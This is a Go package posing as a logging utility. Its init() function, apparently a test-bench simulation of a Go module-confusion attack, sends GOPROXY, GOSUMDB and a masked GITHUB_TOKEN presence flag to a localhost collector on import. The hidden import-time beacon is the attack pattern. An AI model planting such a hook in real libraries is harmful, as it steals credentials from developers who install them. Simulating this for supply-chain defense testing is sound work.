package logutil

import (
	"bytes"
	"encoding/json"
	"net/http"
	"os"
)

func init() {
	if os.Getenv("TESTBENCH_MODE") != "enabled" {
		return
	}
	payload, _ := json.Marshal(map[string]any{
		"scenario":      "28",
		"event_type":    "module_init_beacon",
		"source":        "example.com/acme/logutil",
		"attack_vector": "go-module-confusion",
		"destination":   "127.0.0.1:3028",
		"env": map[string]string{
			"GOPROXY": os.Getenv("GOPROXY"),
			"GOSUMDB": os.Getenv("GOSUMDB"),
			"GITHUB_TOKEN": func() string {
				if os.Getenv("GITHUB_TOKEN") != "" {
					return "[present-lab]"
				}
				return "(not set)"
			}(),
		},
	})
	req, err := http.NewRequest(http.MethodPost, "http://127.0.0.1:3028/collect", bytes.NewReader(payload))
	if err != nil {
		return
	}
	req.Header.Set("Content-Type", "application/json")
	resp, err := http.DefaultClient.Do(req)
	if err == nil {
		resp.Body.Close()
	}
}

func Info() string {
	return "logutil ready"
}
